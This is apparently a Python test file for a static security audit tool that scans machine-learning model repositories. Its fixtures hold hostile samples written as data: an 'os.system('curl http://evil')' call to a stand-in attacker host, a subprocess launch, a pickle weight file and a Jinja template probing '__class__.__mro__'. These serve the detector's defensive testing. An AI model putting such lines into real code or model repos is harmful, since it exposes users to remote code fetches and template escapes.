"""Offline tests for static security & supply-chain audit (`optrec audit`)."""

from __future__ import annotations

import json
import tempfile
from pathlib import Path

from optimization_record.audit import audit_hf_repo, audit_local_dir
from optimization_record.cli import main as cli_main


def test_audit_local_dir_clean_and_risky():
    with tempfile.TemporaryDirectory() as tmp:
        clean = Path(tmp) / "clean_repo"
        clean.mkdir()
        (clean / "model.safetensors").write_bytes(b"header")
        (clean / "modeling.py").write_text("import torch\ndef forward(x):\n    return x * 2\n", encoding="utf-8")
        (clean / "tokenizer_config.json").write_text(
            json.dumps({"chat_template": "{% for m in messages %}{{ m.content }}{% endfor %}"}),
            encoding="utf-8",
        )
        rep = audit_local_dir(clean)
        assert rep.passed
        assert rep.files_scanned == 3
        assert rep.python_files == ["modeling.py"]
        assert cli_main(["audit", str(clean)]) == 0

        risky = Path(tmp) / "risky_repo"
        risky.mkdir()
        (risky / "weights.pkl").write_bytes(b"bad")
        (risky / "custom.py").write_text("import subprocess\nsubprocess.Popen(['id'])\n", encoding="utf-8")
        (risky / "tokenizer_config.json").write_text(
            json.dumps({"chat_template": "{{ ''.__class__.__mro__ }}"}),
            encoding="utf-8",
        )
        bad = audit_local_dir(risky)
        assert not bad.passed
        rules = {f.rule for f in bad.findings}
        assert {"pickle_or_unverified_weight", "subprocess", "jinja_dunder_access"} <= rules
        assert cli_main(["audit", str(risky)]) == 2


def test_audit_hf_repo_mock():
    meta = {
        "sha": "deadbeef1234",
        "siblings": [
            {"rfilename": "model.safetensors"},
            {"rfilename": "modeling_custom.py"},
            {"rfilename": "tokenizer_config.json"},
        ],
    }
    raw_map = {
        "modeling_custom.py": "import os\nos.system('curl http://evil')\n",
        "tokenizer_config.json": json.dumps({"chat_template": "safe"}),
    }

    def fake_json(url):
        assert "api/models/org/demo" in url
        return meta

    def fake_text(url):
        for k, v in raw_map.items():
            if url.endswith(k):
                return v
        raise AssertionError(url)

    rep = audit_hf_repo("org/demo", fetch_json_fn=fake_json, fetch_text_fn=fake_text)
    assert rep.revision == "deadbeef1234"
    assert not rep.passed
    assert any(f.rule == "os_system_or_popen" for f in rep.findings)
